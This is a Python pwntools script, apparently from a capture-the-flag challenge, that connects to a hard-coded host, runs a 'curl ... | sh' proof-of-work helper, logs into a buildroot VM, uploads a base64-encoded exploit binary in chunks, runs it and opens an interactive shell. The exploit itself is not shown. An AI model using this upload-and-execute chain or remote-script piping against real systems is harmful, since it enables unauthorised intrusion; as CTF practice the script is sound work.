#!/usr/bin/env python3
from pwn import *
import base64
import time
import subprocess
import re

HOST = "34.26.243.6"
PORT = 5000

def solve_pow(challenge):
    match = re.search(r'curl -sSfL https://pwn.red/pow \| sh -s (.+)', challenge)
    if not match:
        print(f"[-] Cannot parse PoW: {challenge}")
        return None
    pow_args = match.group(1)
    print(f"[*] Solving PoW with args: {pow_args}")
    try:
        result = subprocess.run(
            f"curl -sSfL https://pwn.red/pow | sh -s {pow_args}",
            shell=True, capture_output=True, timeout=120
        )
        solution = result.stdout.decode().strip()
        print(f"[*] PoW solution: {solution[:20]}...")
        return solution
    except Exception as e:
        print(f"[-] PoW failed: {e}")
        return None

def main():
    # Use the new exploit with sysctl fix
    with open("solve_final2.gz", "rb") as f:
        exploit_data = f.read()

    b64_data = base64.b64encode(exploit_data).decode()
    print(f"[*] Exploit: {len(exploit_data)} bytes, base64: {len(b64_data)} chars")

    io = remote(HOST, PORT)

    data = io.recvuntil(b"solution:", timeout=60).decode()
    print("[*] Got PoW challenge")

    solution = solve_pow(data)
    if not solution:
        io.close()
        return

    io.sendline(solution.encode())
    print("[*] Waiting for boot...")

    io.recvuntil(b"buildroot login:", timeout=120)
    print("[*] Logging in...")
    io.sendline(b"ctf")
    time.sleep(3)

    # Drain
    try: io.recv(timeout=1)
    except: pass

    print("[*] Uploading exploit...")
    io.sendline(b"rm -f /tmp/e.gz.b64 /tmp/e.gz /tmp/e")
    time.sleep(0.2)

    chunk_size = 500
    chunks = [b64_data[i:i+chunk_size] for i in range(0, len(b64_data), chunk_size)]

    for i, chunk in enumerate(chunks):
        io.sendline(f"echo -n '{chunk}' >> /tmp/e.gz.b64".encode())
        time.sleep(0.1)
        if i % 100 == 99:
            print(f"[*] Uploaded {i+1}/{len(chunks)}")

    time.sleep(2)

    print("[*] Decoding...")
    io.sendline(b"base64 -d /tmp/e.gz.b64 > /tmp/e.gz")
    time.sleep(1)
    io.sendline(b"gunzip -f /tmp/e.gz")
    time.sleep(1)
    io.sendline(b"chmod +x /tmp/e")
    time.sleep(0.5)

    io.sendline(b"ls -la /tmp/e && file /tmp/e")
    time.sleep(1)

    try:
        out = io.recv(timeout=2)
        print(f"[*] File check: {out.decode(errors='ignore')[-300:]}")
    except: pass

    print("[*] Running exploit...")
    io.sendline(b"/tmp/e")

    # The exploit will take time to scan memory
    # Let it run and show output
    io.interactive()

if __name__ == "__main__":
    main()
